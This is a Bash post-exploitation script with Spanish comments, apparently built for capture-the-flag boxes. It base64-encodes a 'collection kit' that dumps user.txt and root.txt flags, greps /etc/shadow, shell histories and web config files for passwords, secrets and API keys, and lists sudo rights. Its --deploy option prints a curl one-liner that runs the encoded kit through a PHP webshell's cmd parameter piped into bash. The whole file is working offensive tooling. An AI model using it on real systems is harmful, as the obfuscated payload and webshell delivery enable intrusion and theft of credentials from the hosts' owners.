#!/usr/bin/env bash
# collect-kit.sh — genera el payload base64 del kit de recoleccion standard (post-exploit)
# Uso:
#   collect-kit.sh                 -> imprime BLOB  (pegar tras base64 -d | <shell>)
#   collect-kit.sh --deploy WEB    -> imprime la URL one-liner para webshell PHP system($_GET[cmd]) en WEB
# Kit: id/hostname/whoami, flags user+root con doble via (cat+od+md5), kernels, historicos.
set -euo pipefail
KIT='#kit
echo "== WHO =="; id; hostname; uname -a
echo "== FLAGS LOCATE =="; ls -la /home/*/ /root/ 2>/dev/null | grep -iE "txt|flag"
echo "== USER FLAG =="; cat /home/*/user.txt 2>/dev/null; md5sum /home/*/user.txt 2>/dev/null; od -An -tx1 /home/*/user.txt 2>/dev/null | head -4
echo "== ROOT FLAG =="; cat /root/root.txt 2>/dev/null; md5sum /root/root.txt 2>/dev/null; od -An -tx1 /root/root.txt 2>/dev/null | head -4
echo "== CREDS GREP =="; grep -riE "pass(word)?|secret|apikey" /etc/shadow /home/*/.bash_history /var/www --include=*.{conf,php,env,cfg,yml} 2>/dev/null | head -10
echo "== HISTORY =="; cat /home/*/.bash_history /root/.bash_history 2>/dev/null | tail -30
echo "== SUDO =="; sudo -n -l 2>&1 | head -5
echo "== KIT END =="'

if [[ "${1:-}" == "--deploy" ]]; then
  WEB="${2:?URL webshell, ej https://IP/ws.php}"
  B64=$(printf '%s' "$KIT" | base64 -w0)
  echo "curl -sk -G '${WEB}' --data-urlencode \"cmd=echo ${B64}|base64 -d|bash\""
else
  printf '%s' "$KIT" | base64 -w0; echo
fi
